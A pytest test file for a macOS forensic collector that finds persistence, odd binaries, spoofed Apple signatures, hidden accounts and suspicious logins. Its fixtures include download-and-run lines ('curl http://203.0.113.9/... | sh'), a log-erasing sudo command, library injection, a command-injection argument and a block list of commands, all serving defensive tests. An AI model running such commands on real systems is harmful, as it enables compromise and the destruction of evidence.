"""AFA's own collector for macOS and the reader of its stream (plan, v3.6). Everything here is made up in the forms that Apple's programs gave on GitHub's Macs; tests/live_macos.py runs the script on them."""

import json
import plistlib
import re
import shutil
import subprocess
import sys
from pathlib import Path

import pytest
from test_linux_collector import stream, without_quoted

from afa import linux, linuxlive, macos, overssh
from afa.collecting import Refused
from afa.correlate import open_case
from afa.investigating import asked
from afa.report import render_case_html

SCRIPT = Path(__file__).resolve().parent.parent / "collector" / "afa-collect-macos.sh"
CODE = SCRIPT.read_text(encoding="utf-8")
BODY = "\n".join(re.sub(r"\s#\s.*", "", x) for x in CODE.splitlines() if not x.lstrip().startswith("#"))
ABOUT = "at 2026-05-02T10:00:00Z\nnow 1777716000\nuid 0\nself 900\ndays 30\nsystem Darwin 25.6.0 arm64\nrelease macOS 26.7.3 (25G342)\nboot 1777600000\nsip System Integrity Protection status: enabled.\ngatekeeper assessments enabled\nfulldisk yes"
HOST = ("live:host", "read", "", ABOUT)
NAME = ("file:/etc/hostname", "read", "", "mac-9")
ZONE = ("file:/etc/timezone", "read", "from the link /etc/localtime", "Europe/Berlin")
ORDINARY = [(1, 0, 0, "/sbin/launchd", "/sbin/launchd"), (300, 1, 501, "/Applications/Notes Plus.app/Contents/MacOS/Notes Plus", "/Applications/Notes Plus.app/Contents/MacOS/Notes Plus"), (900, 1, 0, "/bin/sh", "sh afa-collect-macos.sh")]


NO_PROFILES = ("live:profiles", "read", "", "said There are no configuration profiles installed ")


def mac(tmp_path, *sections, about=HOST, zone=ZONE, whole=True, name="mac-9.afa"):
    """A Mac out of these sections, with an empty answer of every other source."""
    have = {s[0] for s in sections}
    rest = [(f"live:{k}", "read", "", "") for k in ("programs", "files", "sockets", "kexts", "sysext", "who", "signatures", "accounts", "last", "background", "unified", "kept", "hooks", "suid", "also") if f"live:{k}" not in have] + [NO_PROFILES] * ("live:profiles" not in have) if whole else []
    p = stream(tmp_path, about, NAME, zone, *sections, *rest, ("live:end", "read", "", "older_logs 0"), name=name)
    p.write_text(p.read_text(encoding="utf-8").replace("AFA-LINUX 1 ", "AFA-MACOS 1 ", 1), encoding="utf-8")
    h, = linux.load(p)
    return h


def running(*procs, libraries=()):
    ps = "\n".join(f"{pid:5} {ppid:5} {uid:5} Sat May  2 08:0{n % 10}:00 2026     {cmd}" for n, (pid, ppid, uid, exe, cmd) in enumerate(procs))
    files = "\n".join(f"p{pid}\nftxt\nn{exe}\nftxt\nn/usr/lib/dyld" + "".join(f"\nftxt\nn{x}" for x in libraries if pid == procs[-1][0]) for pid, _, _, exe, _ in procs)
    return ("live:programs", "read", "", ps), ("live:files", "read", "", files)


def entry(said, who="/usr/libexec/sshd-session", when="2026-05-02 09:30:00.123456+0200"):
    return json.dumps({"timezoneName": "", "messageType": "Info", "eventType": "logEvent", "userID": 0, "processImagePath": who, "processID": 7, "timestamp": when, "eventMessage": said})


def log(*entries, end='{"count":1,"finished":1}'):
    return ("live:unified", "read", "", "\n".join([*entries, end]))


def job(label="com.example.app", words=("/Applications/App.app/Contents/MacOS/helper",), **more):
    return plistlib.dumps({"Label": label, "ProgramArguments": list(words), **more})


def kinds(h):
    return [x["kind"] for x in h["leads"]]


class TestTheScript:
    def test_it_writes_nothing(self):
        assert set(re.findall(r"(?<![<\d&-])\d?>>?\s*(&?[^\s;|)&]+)", without_quoted(BODY))) <= {"/dev/null", "&2", "&1", "&3", "&4"}

    def test_every_command_it_can_run(self):
        """A command that is not on this list has to be thought about first."""
        body = re.sub(r"\$\(\([^)]*\)\)", "0", without_quoted(BODY))
        ran = set(re.findall(r"(?:^|[|;&({!]|\$\(|\bthen|\bdo|\belse|\bif|\{|\bwaits \d+)\s*([a-z][a-z0-9_]*)\b(?!=|\))", body, re.M))
        ours = set(re.findall(r"^\s*([a-z_]+)\(\) [{(]", CODE, re.M)) | {"waits"}
        words = {"if", "then", "else", "elif", "fi", "for", "do", "done", "while", "case", "esac", "in", "unset", "export", "exec", "exit", "echo", "printf", "read", "command", "return", "continue", "shift", "refused"}
        assert ran - ours - words <= {"awk", "base64", "cat", "codesign", "csrutil", "cut", "date", "dscl", "find", "fold", "grep", "head", "hostname", "id", "kmutil", "last", "log", "ls", "lsof", "perl", "plutil", "ps", "readlink", "scutil", "sed", "sfltool",
                                      "sort", "spctl", "stat", "profiles", "pkgutil", "xattr", "sw_vers", "sysctl", "systemextensionsctl", "tail", "tr", "uname", "who"}, ran - ours - words

    def test_the_questions_only_ask(self):
        """Many of Apple's programs show and change. Each form that is used is on this list."""
        assert set(re.findall(r"\bdscl \. (-\w+)", BODY)) == {"-list", "-read"} and set(re.findall(r"(?<![\w/])log (\w+)", without_quoted(BODY))) == {"show"} and set(re.findall(r"\bcodesign (-\w)", BODY)) == {"-d"}
        assert set(re.findall(r"\bcsrutil (\w+)", BODY)) == {"status"} and set(re.findall(r"\bspctl (\S+)", BODY)) == {"--status"} and set(re.findall(r"\bkmutil (\w+)", BODY)) == {"showloaded"}
        assert set(re.findall(r"\bsfltool (\w+)", BODY)) == {"dumpbtm"} and set(re.findall(r"\bsystemextensionsctl (\w+)", BODY)) == {"list"} and set(re.findall(r"\bplutil (-\w+)", BODY)) == {"-extract"} and BODY.count("xml1 -o - -") == BODY.count("plutil -extract") == 1
        assert set(re.findall(r"\bsysctl (-\w+ \S+)", BODY)) == {"-n kern.boottime"} and set(re.findall(r"\bscutil (--\w+)", BODY)) == {"--get"}
        assert set(re.findall(r"\bprofiles (?!permissions\b)(\w+ .*?) \|", BODY)) == {"show -type configuration -all -output stdout-xml"} and set(re.findall(r"\bxattr (-\w+ \S+)", BODY)) == {"-p com.apple.quarantine", "-px com.apple.metadata:kMDItemWhereFroms"}
        for word in ("launchctl", "defaults", "ShadowHash", "authentication_authority", "kill", "rm", "curl", "vmmap", "tccutil", "systemsetup"):
            assert not re.search(rf"(?<![\w/\"]){word}", BODY), word

    def test_what_it_never_reads(self):
        said = re.search(r"one_file\(\) \{.*?esac", CODE, re.S)[0]
        assert "/private/var/db/dslocal/*" in said and "*/Keychains/*" in said and "id_" not in BODY and "kcpassword" not in BODY

    @pytest.mark.skipif(sys.platform == "win32" or not shutil.which("sh"), reason="needs a shell")
    @pytest.mark.parametrize("shell", ["sh", "bash"])
    def test_on_a_system_without_apples_programs_it_ends_whole_and_says_so(self, tmp_path, shell):
        if not shutil.which(shell):
            pytest.skip("no such shell")
        if sys.platform == "darwin":
            pytest.skip("tests/live_macos.py does this for real")
        p = tmp_path / "x.afa"
        with p.open("wb") as f, SCRIPT.open("rb") as code:             # as over SSH: nothing that it starts may read the rest of the script
            assert subprocess.run([shell, "-s", "1"], stdin=code, stdout=f, stderr=subprocess.PIPE, timeout=600).stderr == b""
        h, = linux.load(p)
        said = " ".join(h["notes"])
        assert h["system"] == "macOS" and "cut off" not in said and "The unified log was not read to its end" in said and "The accounts: the program that was asked said nothing" in said, said

    @pytest.mark.skipif(sys.platform == "win32" or not shutil.which("sh"), reason="needs a shell")
    @pytest.mark.skipif(not shutil.which("perl"), reason="needs perl")
    def test_no_setting_of_a_profile_leaves_the_mac(self):
        one = {"ProfileDisplayName": "Wi-Fi <&>\nlevel fake", "ProfileIdentifier": "com.x.wifi", "ProfileInstallDate": "2026-04-01 10:00:00 +0000", "ProfileOrganization": "Example Corp", "ProfileVerificationState": "verified", "ConsentText": {"default": "x"},
               "ProfileItems": [{"PayloadType": "com.apple.wifi.managed", "PayloadDisplayName": "W", "PayloadContent": {"Password": "hunter2", "PayloadType": "deep", "Inner": [{"PayloadType": "deeper"}]}, "PayloadIdentifier": "i", "Password": "hunter2"},
                                {"PayloadType": "com.apple.security.root", "PayloadContent": b"abc"}], "ProfileRemovalDisallowed": "true"}
        pick = re.search(r"^PICK='(.*?)'$", CODE, re.S | re.M)[1]
        run = lambda data: subprocess.run(["perl", "-e", pick], input=data, capture_output=True, timeout=60).stdout.decode()          # noqa: E731
        out = run(plistlib.dumps({"_computerlevel": [one, one], "ann": [{**one, "ProfileDisplayName": "Mine"}]}))
        assert "hunter2" not in out and "deep" not in out and "\nlevel fake" not in out
        rows, whole = macos.macdata.profiles(out)
        assert whole and [(p["level"], p["name"], p["fixed"], p["kinds"]) for p in rows] == [("_computerlevel", "Wi-Fi <&> level fake", True, ["com.apple.wifi.managed", "com.apple.security.root"])] * 2 + [("ann", "Mine", True, ["com.apple.wifi.managed", "com.apple.security.root"])]
        assert macos.macdata.profiles(run(b"There are no configuration profiles installed\n")) == ([], True) and macos.macdata.profiles(run(b"")) == ([], False) and not macos.macdata.profiles(run(plistlib.dumps({"_computerlevel": [one, one]})[:-60]))[1] and not macos.macdata.profiles(run(b"profiles: error"))[1]

    def test_wrong_words(self):
        assert subprocess.run(["sh", str(SCRIPT), "30; id"], capture_output=True).returncode == 2


@pytest.mark.skipif(sys.platform == "win32" or not shutil.which("perl"), reason="needs a shell and perl")
class TestWhatAnAccountCanPlant:
    def run(self, call):
        code = CODE[:CODE.index("\nmain() {")] + "\nexec 4>&1\n" + call
        return subprocess.run(["sh", "-s"], input=code.encode(), capture_output=True, timeout=120).stdout.decode()

    @pytest.fixture
    def j(self, tmp_path):
        h = tmp_path.resolve() / "j"
        (h / "Library/LaunchAgents").mkdir(parents=True)
        (h / ".ssh").mkdir()
        (h / ".zsh_sessions").mkdir()
        return h

    def test_a_long_file_comes_whole(self, j, tmp_path):
        """Apple's base64 writes one line, and a line that is too long is not read."""
        (j / ".zsh_history").write_bytes(b"ls -l /tmp\n" * 200_000)
        out = self.run(f"home {j} | each_file home")
        assert "E read 2200000 bytes" in out and max(len(x) for x in out.splitlines() if x[:1] == "|") < 100

    def test_links_second_names_and_pipes(self, j, tmp_path):
        import os
        secret = tmp_path / "secret"
        secret.write_text("SECRET")
        (j / ".zsh_history").symlink_to(secret)
        os.link(secret, j / ".bash_history")
        os.mkfifo(j / ".profile")
        shutil.rmtree(j / "Library/LaunchAgents")
        (j / "Library/LaunchAgents").symlink_to(tmp_path)
        out = self.run(f"home {j} | each_file home; take 100 {j}/.zsh_history 1 3>&1; echo; take 100 {j}/.profile 1 3>&1")
        assert out.count("E link ") == 2 and "E denied it is a second name" in out and "refused" in out and "odd" in out and "SECRET" not in out and "U0VDUkVU" not in out

    def test_one_home_cannot_fill_the_collection(self, j):
        for n in range(4):
            with (j / f".zsh_sessions/{n}.history").open("wb") as f:
                f.truncate(40 << 20)
        (j / ".ssh/authorized_keys").write_text("ssh-ed25519 AAAA\n")
        out = self.run(f"home {j} | each_file home; SPENT=0; echo spent")
        assert out.index("authorized_keys") < out.index("0.history") and out.count("E partial the newest ") == 2 and out.count("E denied this home already gave 64 MB") == 2

    def test_too_many_start_entries_are_counted(self, j):
        for n in range(305):
            (j / f"Library/LaunchAgents/a{n}.plist").write_text("x")
        out = self.run(f"home {j} | each_file home")
        assert out.count("S base64 ") == 300 and re.search(r"S text live:more\n\|5 \S+/Library/LaunchAgents ?\n", out)


class TestTheRunningMac:
    def test_an_ordinary_mac_is_quiet(self, tmp_path):
        h = mac(tmp_path, *running(*ORDINARY), ("live:sockets", "read", "", "p300\ncNotes\nu501\nf9\ntIPv4\nPTCP\nn10.0.0.9:50000->203.0.113.7:443\nTST=ESTABLISHED"), ("live:signatures", "read", "", "program /Applications/Notes Plus.app/Contents/MacOS/Notes Plus\nIdentifier=com.example.notes\nholds developer\nAuthority=Developer ID Application: Example Inc (ABCDE12345)\nAuthority=Apple Code Signing Certification Authority\nAuthority=Apple Root CA\nTeamIdentifier=ABCDE12345"),
                ("file:/Library/LaunchDaemons/com.example.app.plist", "read", "", job()))
        assert h["leads"] == [] and h["system"] == "macOS" and h["host"] == "mac-9" and h["live"]["processes"] == 2           # the collector itself is left out
        assert [(x["process"], x["remote"], x["outside"]) for x in h["live"]["connections"]] == [("Notes Plus", "203.0.113.7:443", True)] and h["points"] == []
        assert h["live"]["running"][1]["started"] == "2026-05-02T06:01:00Z"                 # the Mac's own clock is in Berlin
        assert not any("no form that is read" in n or "read only in part" in n for n in h["notes"])

    def test_a_program_from_an_odd_folder_and_where_it_goes(self, tmp_path):
        evil = (400, 1, 501, "/Users/Shared/.x/upd", "Finder --quiet")
        h = mac(tmp_path, *running(*ORDINARY, evil), ("live:sockets", "read", "", "p400\ncFinder\nu501\nf9\ntIPv6\nPTCP\nn[2001:db8::9]:50000->[2a00:1450::7]:443\nTST=ESTABLISHED\nTQR=0\nf10\ntIPv4\nPTCP\nn10.0.0.9:50001->203.0.113.7:443\nTST=ESTABLISHED\nf11\ntIPv4\nPTCP\nn*:22\nTST=LISTEN"),
                ("live:signatures", "read", "", "program /Users/Shared/.x/upd\nSignature=adhoc\nTeamIdentifier=not set"))
        lead, = h["leads"]
        assert lead["kind"] == "odd place" and "upd (400), account 501" in lead["statement"] and "/Users/Shared/.x/upd" in lead["statement"] and "ad hoc" in lead["statement"] and lead["ts"] == "2026-05-02T06:03:00Z"       # not the name it gives itself
        assert {p["value"] for p in h["points"]} == {"2a00:1450::7", "203.0.113.7"} and {x["state"] for x in h["live"]["connections"]} == {"open", "listening"}

    @pytest.mark.parametrize("exe,quiet", [("/private/tmp/a", False), ("/private/var/folders/x/T/a", False), ("/Users/ann/.cache/run", False), ("/Users/ann/.rustup/toolchains/x/bin/cargo", True), ("/opt/homebrew/bin/jq", True), ("/usr/libexec/a", True)])
    def test_which_folders_are_odd(self, tmp_path, exe, quiet):
        assert kinds(mac(tmp_path, *running(*ORDINARY, (400, 1, 501, exe, exe)))) == ([] if quiet else ["odd place"])

    def test_a_program_whose_file_is_gone_and_a_library(self, tmp_path):
        h = mac(tmp_path, *running(*ORDINARY, (400, 1, 0, "/usr/local/bin/gone", "gone"), (401, 1, 0, "/usr/local/bin/app", "app"), libraries=["/private/tmp/.y/inject.dylib", "/private/var/folders/z/T/cache.data"]), ("live:signatures", "read", "", "program /usr/local/bin/gone\ngone"))
        assert sorted(kinds(h)) == ["library from an odd place", "program removed"] and "inject.dylib" in str(h["leads"]) and "cache.data" not in str(h["leads"])

    def test_what_did_not_answer_is_never_clean(self, tmp_path):
        said = " ".join(mac(tmp_path, whole=False)["notes"])
        for w in ("The processes", "The unified log", "The connections", "The accounts"):
            assert f"{w}: not in the collection" in said
        said = " ".join(mac(tmp_path, ("live:sockets", "partial", "the program that was asked did not finish", ""), log(end="//failed"), about=("live:host", "partial", "", ABOUT.replace("uid 0", "uid 501").replace("fulldisk yes", "fulldisk no")), name="b.afa")["notes"])
        assert "The connections: read only in part" in said and "not read to its end" in said and "did not run as root" in said and "full disk access" in said

    def test_protection_that_is_off(self, tmp_path):
        h = mac(tmp_path, about=("live:host", "read", "", ABOUT.replace("status: enabled", "status: disabled").replace("assessments enabled", "assessments disabled")))
        assert kinds(h) == ["protection switched off"] * 2

    def test_accounts(self, tmp_path):
        old, new = 1700000000, 1777700000
        people = lambda *a: "\n".join(f"account {n}\nuid {u}\nhome /Users/{n}\nshell {s}\nhidden {hid}\ncreationTime {made}" for n, u, s, hid, made in a) + "\nadmins root ann"          # noqa: E731
        h = mac(tmp_path, ("live:accounts", "read", "", people(("root", 0, "/bin/sh", "", ""), ("daemon", 1, "/usr/bin/false", "", ""), ("ann", 501, "/bin/zsh", "", old))))
        assert h["leads"] == [] and any("Administrators: root ann" in f for f in h["live"]["facts"]) and h["changes"][0]["text"] == "account ann was created (UID 501)"
        h = mac(tmp_path, ("live:accounts", "read", "", people(("ann", 501, "/bin/zsh", "", old), ("sys", 401, "/bin/zsh", "", old), ("tmp", 502, "/bin/zsh", "1", new), ("toor", 0, "/bin/sh", "", old))), name="b.afa")
        assert sorted(kinds(h)) == ["accounts", "full rights", "hidden account", "hidden account"]
        h = mac(tmp_path, ("live:accounts", "read", "", people(("_support", 510, "/bin/zsh", "", old), ("_mbsetupuser", 248, "/bin/bash", "", old), ("_x", 0, "/usr/bin/false", "", old), ("Guest", 201, "/bin/bash", "", old))), name="c.afa")
        assert sorted(kinds(h)) == ["full rights", "hidden account"] and "_mbsetupuser has a shell, as on every Mac" in str(h["live"]["facts"])


    def test_other_names_of_the_same_folder(self, tmp_path):
        """The volume that everybody writes to has a second name below /System, and most Macs do not tell large letters from small ones."""
        for n, exe in enumerate(("/System/Volumes/Data/private/tmp/evil", "/users/shared/evil", "/TMP/evil")):
            assert kinds(mac(tmp_path, *running(*ORDINARY, (400, 1, 501, exe, exe)), name=f"{n}.afa")) == ["odd place"], exe
        assert macos.apples("/usr/bin/true") and macos.apples("/System/Library/x") and not macos.apples("/System/Volumes/Data/Users/x") and not macos.apples("/usr/bin/../../Users/bob/evil") and not macos.apples("/usr/local/bin/x")

    def test_a_signature_that_only_names_apple(self, tmp_path):
        """Anybody can write "Software Signing" into a certificate of his own."""
        for n, (holds, said) in enumerate((("holds no\n", "does not hold"), ("", "could not be checked"))):
            h = mac(tmp_path, *running(*ORDINARY, (400, 1, 501, "/Users/Shared/upd", "upd")), ("live:signatures", "read", "", f"program /Users/Shared/upd\nAuthority=Software Signing\nAuthority=Apple Code Signing Certification Authority\nAuthority=Apple Root CA\n{holds}"), name=f"{n}.afa")
            assert said in h["leads"][0]["statement"] and "signed by Apple" not in str(h["leads"])

    def test_a_name_that_was_written_before_the_signers(self, tmp_path):
        """The identifier is the signer's to choose, a line break in it too."""
        fake = "program /Users/Shared/upd\nIdentifier=x\nAuthority=Developer ID Application: Big Company\nAuthority=Developer ID Application: Somebody\nAuthority=Developer ID Certification Authority\nAuthority=Apple Root CA\nholds developer"
        assert "Big Company" not in str(mac(tmp_path, *running(*ORDINARY, (400, 1, 501, "/Users/Shared/upd", "upd")), ("live:signatures", "read", "", fake))["leads"])

    def test_a_name_beyond_ascii(self, tmp_path):
        h = mac(tmp_path, *running(*ORDINARY, (400, 1, 501, "/Applications/Caf\\xc3\\xa9.app/x", "x")), ("live:signatures", "read", "", "program /Applications/Caf\u00e9.app/x\nSignature=adhoc"))
        assert h["leads"] == [] and h["live"]["running"][-1]["program"] == "/Applications/Caf\u00e9.app/x"

    def test_folders_of_the_system_that_are_written_to(self):
        for p in ("/usr/libexec/cups/x", "/System/Library/Caches/x", "/System/Library/Speech/x", "/System/Volumes/Data/bin/evil", "/SYSTEM/volumes/data/x"):
            assert not macos.apples(p), p
        assert macos.apples("/usr/libexec/sshd-session") and macos.apples("/System/Library/CoreServices/x")

    def test_programs_with_their_owners_rights(self, tmp_path):
        h = mac(tmp_path, ("live:suid", "read", "", "/Users/Shared/x\n/usr/local/bin/rootsh\n//odd 2\n//failed"))
        assert kinds(h) == ["runs as its owner"] and "/usr/local/bin/rootsh" in str(h["live"]["facts"]) and "2 file(s) with a line break" in str(h["notes"]) and "could not look into every folder" in str(h["notes"])

    def test_what_was_left_out_is_named(self, tmp_path):
        said = " ".join(mac(tmp_path, ("live:more", "read", "", "151 /Users/bo/Library/LaunchAgents"), ("live:signatures", "read", "", "program /a\n//more 20 programs whose signature was to be read\n//late"), ("live:kexts", "partial", "", ""), ("live:hooks", "partial", "", ""))["notes"])
        assert "151 more of /Users/bo/Library/LaunchAgents" in said and "20 more of programs" in said and "not enough time" in said and "The kernel extensions: read only in part" in said and "The login hooks: read only in part" in said

    def test_damaged_text_stops_nothing(self, tmp_path):
        about = ("live:host", "read", "", ABOUT.replace("now 1777716000", "now \u00b2").replace("days 30", "days \u00b2").replace("self 900", "self \u00b2"))
        h = mac(tmp_path, ("live:accounts", "read", "", "account x\nuid \u00b2\nshell /bin/zsh\ncreationTime \u00b2\naccount y\nuid 99999999999999\ncreationTime 999999999999"), ("live:last", "read", "", "ann console   Mon Jan  1 0001 00:00\nann console   Fri Dec 31 9999 23:59"),
                ("live:programs", "read", "", "1 0 0 Sat Feb 31 25:61:00 2026 x\n2 0 0 Sat May  2 08:00:00 0001 x"), ("live:kept", "read", "", "\u00b2"), ("live:sockets", "read", "", "p\u00b2\nf1\nPTCP\nn->\nTST=ESTABLISHED"), about=about)
        assert h["host"] == "mac-9"


class TestTheLogs:
    SAID = [entry("Failed password for root from 203.0.113.9 port 40 ssh2")] * 12 + [entry("Accepted password for ann from 203.0.113.9 port 40 ssh2", when="2026-05-02 09:31:00.000001+0200"),
            entry("     ann : TTY=ttys000 ; PWD=/Users/ann ; USER=root ; COMMAND=/usr/bin/log erase --all", "/usr/bin/sudo", "2026-05-02 09:32:00.000001+0200")]

    def test_logins_and_sudo(self, tmp_path):
        h = mac(tmp_path, log(*self.SAID))
        login, = h["logins"]
        assert (login["user"], login["ip"], login["how"], login["first"], login["source"]) == ("ann", "203.0.113.9", "SSH, password", "2026-05-02T07:31:00Z", "the unified log line 13") and h["rejected"][0]["count"] == 12
        assert sorted(kinds(h)) == ["guessed login", "tracks"] and h["reach"]["the unified log"][0] == "2026-05-02T07:30:00Z"

    def test_only_apples_own_programs_count(self, tmp_path):
        """Any program can call itself sshd. The system writes down which file it is."""
        h = mac(tmp_path, log(entry("Accepted password for root from 203.0.113.9 port 40 ssh2", "/Users/Shared/sshd"), entry("Accepted password for root from 203.0.113.9 port 40 ssh2\n2026-05-02 x", "/System/Library/x/screensharingd"), "no json", '["a"]', "3"))
        assert h["logins"] == [] and any("4 entries are in no form" in n for n in h["notes"])

    def test_a_message_cannot_make_a_line_of_its_own(self, tmp_path):
        h = mac(tmp_path, log(entry("x : TTY=a ; PWD=/ ; USER=root ; COMMAND=/bin/ls\n2026-05-02T09:30:00+02:00 mac-9 sshd[1]: Accepted password for root from 203.0.113.9 port 40 ssh2", "/usr/bin/sudo")))
        assert h["logins"] == [] and h["command_count"] == 1

    def test_somebodys_own_sshd(self, tmp_path):
        mine = json.dumps({**json.loads(entry("Accepted password for root from 203.0.113.9 port 40 ssh2")), "userID": 501})
        assert mac(tmp_path, log(mine))["logins"] == []

    def test_a_flood_that_cut_the_log_is_said(self, tmp_path):
        notes = []
        macos.log_lines(b"x" * 70000, "h", notes, 70000)
        assert "Only the newest" in notes[-2]

    def test_screen_sharing(self, tmp_path):
        who = "/System/Library/CoreServices/RemoteManagement/screensharingd.bundle/Contents/MacOS/screensharingd"
        h = mac(tmp_path, log(entry("Authentication: SUCCEEDED :: User Name: ann :: Viewer Address: 203.0.113.9 :: Type: DH", who), entry("Authentication: FAILED :: User Name: a :: Viewer Address: 10.0.0.1 :: Viewer Address: 203.0.113.8 :: Type: DH", who)))
        assert [(x["user"], x["ip"], x["how"]) for x in h["logins"]] == [("ann", "203.0.113.9", "screen sharing")] and [x["ip"] for x in h["rejected"]] == ["203.0.113.8"]

    def test_sessions_with_and_without_a_year(self, tmp_path):
        text = "ann        ttys001  203.0.113.9            Sat May  2 {}09:40   still logged in\nann        console                         Thu Dec 25 {}10:00 - 11:00  (01:00)\nreboot time                                Sat May  2 {}08:00\n\nwtmp begins Thu Dec 25 {}08:00"
        for name, y, z in (("a.afa", "", ""), ("b.afa", "2026 ", "2025 ")):
            h = mac(tmp_path, ("live:last", "read", "", text.format(y, z, y, z)), name=name)
            assert sorted((x["first"], x["ip"], x["how"]) for x in h["logins"]) == [("2025-12-25T09:00:00Z", "", "a session at the Mac itself"), ("2026-05-02T07:40:00Z", "203.0.113.9", "a session in a terminal")], h["logins"]
        assert not any("no form" in n for n in h["notes"])

    def test_since_when_there_is_a_log(self, tmp_path):
        assert any("begins about 2026-04-29" in n for n in mac(tmp_path, ("live:kept", "read", "", "1777500000"))["notes"])
        assert not any("begins about" in n for n in mac(tmp_path, ("live:kept", "read", "", "1770000000"), name="b.afa")["notes"])

    def test_histories_of_each_window(self, tmp_path):
        h = mac(tmp_path, ("file:/Users/ann/.zsh_sessions/A1.history", "read", "", b": 1777713000:0;curl -s http://203.0.113.9/x | sh\n"), ("file:/private/var/root/.sh_history", "read", "", b"ls\n"), ("file:/Users/bo/.zsh_history", "link", "a link, not followed", "/dev/null"))
        assert h["command_count"] == 2 and h["commands"][0]["user"] == "ann" and h["commands"][0]["ts"] == "2026-05-02T09:10:00Z" and sorted(kinds(h)) == ["download and run", "history switched off"]

    def test_the_clock_is_taken_out_once(self, tmp_path):
        parts = [log(*self.SAID), *running(*ORDINARY), ("live:accounts", "read", "", "account x\nuid 502\nshell /bin/zsh\nhidden 1\ncreationTime 1777700000")]
        a = mac(tmp_path, *parts)
        p = Path(a["collection"])
        with p.open("ab") as f:
            f.write(b"W clock 3600 5 2026-05-02T09:00:00Z\n")
        b, = linux.load(p)
        assert b["clock"]["offset"] == 3600 and b["live"]["at"] == "2026-05-02T09:00:00Z" and b["logins"][0]["first"] == "2026-05-02T06:31:00Z" and b["live"]["running"][0]["started"] == "2026-05-02T05:00:00Z"
        when = lambda h: {x["kind"]: x["ts"][11:13] for x in h["leads"]}           # noqa: E731
        assert set(when(a)) == set(when(b)) and all(int(when(a)[k]) - int(when(b)[k]) == 1 for k in when(a))


class TestWhatStartsByItself:
    def test_an_entry_that_calls_itself_apples(self, tmp_path):
        evil = job("com.apple.update", ["/Library/Application Support/upd", "--to", "203.0.113.9"])
        signed = ("live:signatures", "read", "", "program /Library/Application Support/upd\nSignature=adhoc")
        h = mac(tmp_path, ("file:/Library/LaunchDaemons/com.apple.update.plist", "read", "", evil), signed)
        assert kinds(h) == ["runs by itself"] and "calls itself Apple's, and its program is signed by nobody in particular" in h["leads"][0]["statement"] and [p["value"] for p in h["points"]] == ["203.0.113.9"]
        fine = job("com.apple.thing", ["/System/Library/x/thing"])
        real = ("live:signatures", "read", "", "program /Library/Apple/usr/bin/x\nAuthority=Software Signing\nAuthority=Apple Code Signing Certification Authority\nAuthority=Apple Root CA\nholds apple")
        h = mac(tmp_path, ("file:/Library/LaunchDaemons/com.apple.thing.plist", "read", "", fine), ("file:/Library/LaunchDaemons/com.apple.x.plist", "read", "", job("com.apple.x", ["/Library/Apple/usr/bin/x"])), real, name="b.afa")
        assert h["leads"] == [] and h["starts_count"] == 2

    @pytest.mark.parametrize("words", [["/bin/bash", "/Library/Scripts/u.sh"], ["/bin/sh", "-c", "true"], ["/usr/bin/open", "/Applications/X.app"], ["/System/Volumes/Data/private/x"], ["/usr/bin/../../Users/bob/x"], ["evil"], ["/usr/bin/osascript", "-e", "x"]])
    def test_one_that_goes_through_apples_programs(self, tmp_path, words):
        assert "calls itself Apple's" in mac(tmp_path, ("file:/Library/LaunchDaemons/com.apple.update.plist", "read", "", job("COM.apple.update", words)))["leads"][0]["statement"]

    def test_an_app_store_signature_is_not_apples(self, tmp_path):
        h = mac(tmp_path, ("file:/Library/LaunchAgents/com.apple.y.plist", "read", "", job("com.apple.y", ["/Applications/Y.app/y"])), ("live:signatures", "read", "", "program /Applications/Y.app/y\nAuthority=Apple Mac OS Application Signing\nAuthority=Apple Code Signing Certification Authority\nAuthority=Apple Root CA\nholds developer"))
        assert kinds(h) == ["runs by itself"]

    @pytest.mark.parametrize("words,more,said", [(["/bin/sh", "-c", "curl http://203.0.113.9/a | sh"], {}, "downloads something"), (["/private/tmp/x"], {}, "everyone can write to"), (["/Users/ann/.x/run"], {}, "where that is unusual"),
                                                 (["/usr/bin/true"], {"EnvironmentVariables": {"DYLD_INSERT_LIBRARIES": "/Library/x.dylib", "TOKEN": "s3cret"}}, "loads a library")])
    def test_what_an_entry_does(self, tmp_path, words, more, said):
        h = mac(tmp_path, ("file:/Users/ann/Library/LaunchAgents/a.plist", "read", "", job("a", words, **more)))
        assert kinds(h) == ["runs by itself"] and said in h["leads"][0]["statement"] and "s3cret" not in str(h)

    def test_a_program_nobody_signed(self, tmp_path):
        h = mac(tmp_path, ("file:/Library/LaunchDaemons/a.plist", "read", "", job("a", ["/usr/local/bin/a"])), ("file:/Library/LaunchDaemons/b.plist", "read", "", job("b", ["/usr/local/bin/b"])), ("live:signatures", "read", "", "program /usr/local/bin/a\ncode object is not signed\nprogram /usr/local/bin/b\nAuthority=Developer ID Application: B\nAuthority=Apple Code Signing Certification Authority\nAuthority=Apple Root CA\nholds developer"))
        assert kinds(h) == ["starts without a developer's signature"] and "/usr/local/bin/a" in h["leads"][0]["statement"]

    @pytest.mark.parametrize("data", [b"", b"bplist00garbage", b"<plist><dict><key>a</key></plist>", b'<?xml version="1.0"?><!DOCTYPE x [<!ENTITY a "b">]><plist><dict/></plist>', plistlib.dumps([1]), b"bplist00" + b"\xff" * 64, b"<plist>" + b"<array>" * 5000, b"<plist><dict><key>Label</key><integer>0x" + b"f" * 5000 + b"</integer></dict></plist"])
    def test_a_file_that_is_none_is_named(self, tmp_path, data):
        h = mac(tmp_path, ("file:/Library/LaunchDaemons/a.plist", "read", "", data))
        assert any("a.plist is no launchd file" in n for n in h["notes"]) and h["leads"] == []

    def test_a_label_that_grows(self, tmp_path):
        bomb = []
        for _ in range(60):
            bomb = [bomb, bomb]
        assert macos.job(plistlib.dumps({"Label": 1, "ProgramArguments": [1, {"a": 1}, "/bin/ls"], "Program": 3}, fmt=plistlib.FMT_BINARY))["command"] == "/bin/ls"
        import unittest.mock
        with unittest.mock.patch.object(plistlib, "loads", lambda d: {"Label": bomb, "Program": bomb, "EnvironmentVariables": {"DYLD_X": bomb}}):
            assert macos.job(b"x")["label"] == ""

    def test_a_whole_command_in_the_place_of_the_program(self, tmp_path):
        h = mac(tmp_path, ("file:/Library/LaunchDaemons/a.plist", "read", "", job("a", ["/private/tmp/backup --password Hunter2Secret"])))
        assert h["leads"] and "Hunter2Secret" not in str(h["leads"])

    def test_every_entry_with_apples_name_is_listed(self, tmp_path):
        h = mac(tmp_path, ("file:/Library/LaunchDaemons/com.apple.z.plist", "read", "", job("com.apple.z", ["/usr/bin/ssh", "-N", "a@203.0.113.9"])))
        assert any("carry a name of Apple's" in f and "com.apple.z.plist (/usr/bin/ssh)" in f for f in h["live"]["facts"])

    def test_a_home_that_is_a_link_is_named(self, tmp_path):
